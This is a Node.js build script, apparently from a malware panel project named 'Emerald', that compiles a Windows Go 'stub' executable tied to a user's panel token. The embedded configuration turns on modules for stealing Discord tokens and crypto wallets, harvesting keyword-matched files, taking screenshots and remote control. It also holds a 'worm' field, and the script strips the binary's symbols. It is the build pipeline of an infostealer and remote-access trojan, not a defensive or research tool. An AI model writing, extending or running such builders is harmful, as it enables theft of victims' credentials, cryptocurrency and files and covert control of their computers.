import "dotenv/config";
import { spawn } from "node:child_process";
import { mkdir } from "node:fs/promises";
import path from "node:path";
import { PrismaClient } from "@prisma/client";

const db = new PrismaClient();
const user = await db.user.findUnique({ where: { email: process.env.DEMO_EMAIL || "demo@emerald.dev" } });

if (!user) {
  console.error("Demo user missing. Run: npm run db:seed");
  process.exit(1);
}

const outDir = path.resolve(".storage", "test");
await mkdir(outDir, { recursive: true });
const out = path.join(outDir, "EmeraldTestClient.exe");

const config = {
  panelUrl: process.env.APP_URL || "http://localhost:3000",
  token: user.agentToken,
  buildId: "",
  version: process.env.LATEST_STUB_VERSION || "1.6.0",
  modules: {
    system_info: { enabled: true },
    screenshot: { enabled: true },
    discord_tokens: { enabled: true },
    crypto_wallets: { enabled: true },
    keyword_files: { enabled: true },
    remote_control: { enabled: true },
  },
  worm: [],
};
const configB64 = Buffer.from(JSON.stringify(config)).toString("base64");

const go = process.env.GO_BIN || "go";
const args = [
  "build",
  "-mod=vendor",
  "-trimpath",
  "-ldflags",
  [
    "-s",
    "-w",
    `-X main.panelURL=${config.panelUrl}`,
    `-X main.agentToken=${config.token}`,
    `-X main.configB64=${configB64}`,
  ].join(" "),
  "-o",
  out,
  ".",
];

console.log(`Building test client for ${user.email} …`);
const child = spawn(go, args, { cwd: path.resolve("stub", "windows"), stdio: "inherit" });
child.on("close", async (code) => {
  await db.$disconnect();
  if (code === 0) {
    console.log(`\nTest client: ${out}`);
    console.log("Start it with double-click or: Start-Process .storage\\test\\EmeraldTestClient.exe");
    console.log("It appears in /remote within a few seconds and writes system/log entries.");
  }
  process.exit(code ?? 1);
});
